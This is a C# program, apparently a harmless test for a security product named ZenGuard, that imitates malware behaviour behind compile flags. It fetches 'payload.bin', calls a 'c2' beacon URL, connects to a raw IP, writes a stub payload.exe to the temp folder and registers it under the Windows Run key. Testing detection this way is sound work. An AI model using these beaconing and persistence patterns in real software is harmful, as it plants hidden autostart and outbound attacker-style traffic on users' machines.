using System;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Threading;
using Microsoft.Win32;

class Program
{
    static void Main()
    {
        Console.WriteLine("ZenGuard deneme programi. Zararli kod yok.");
#if AG || HEPSI
        Net();
#endif
#if KALICI || HEPSI
        Persist();
#endif
        Thread.Sleep(4000);
    }

    static void Net()
    {
        try
        {
            var addresses = Dns.GetHostAddresses("update.zenguard-test.com");
            Console.WriteLine("dns update.zenguard-test.com -> " + addresses[0]);
        }
        catch (Exception ex) { Console.WriteLine("dns: " + ex.Message); }

        try
        {
            var request = (HttpWebRequest)WebRequest.Create("http://update.zenguard-test.com/payload.bin");
            request.Method = "GET";
            request.Timeout = 8000;
            request.UserAgent = "ZenGuardDemo";
            using (var response = request.GetResponse())
                Console.WriteLine("http " + (int)((HttpWebResponse)response).StatusCode);
        }
        catch (Exception ex) { Console.WriteLine("http: " + ex.Message); }

        try
        {
            var request = (HttpWebRequest)WebRequest.Create("https://c2.zenguard-test.net/beacon");
            request.Method = "GET";
            request.Timeout = 8000;
            using (var response = request.GetResponse())
                Console.WriteLine("tls " + (int)((HttpWebResponse)response).StatusCode);
        }
        catch (Exception ex) { Console.WriteLine("tls: " + ex.Message); }

        try
        {
            using (var client = new TcpClient())
            {
                var wait = client.BeginConnect("1.2.3.4", 8081, null, null);
                wait.AsyncWaitHandle.WaitOne(4000);
                Console.WriteLine(client.Connected ? "ip acildi" : "ip engellendi");
            }
        }
        catch (Exception ex) { Console.WriteLine("ip: " + ex.Message); }
    }

    static void Persist()
    {
        var note = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "zenguard-not.txt");
        File.WriteAllText(note, "ZenGuard deneme kaydi");
        Console.WriteLine("dosya " + note);
        var dropped = Path.Combine(Path.GetTempPath(), "payload.exe");
        File.WriteAllBytes(dropped, new byte[] { 0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00 });
        Console.WriteLine("birakilan " + dropped);
        using (var key = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run"))
        {
            key.SetValue("ZenGuardDeneme", dropped);
            Console.WriteLine("kayit Run\\ZenGuardDeneme");
        }
    }
}
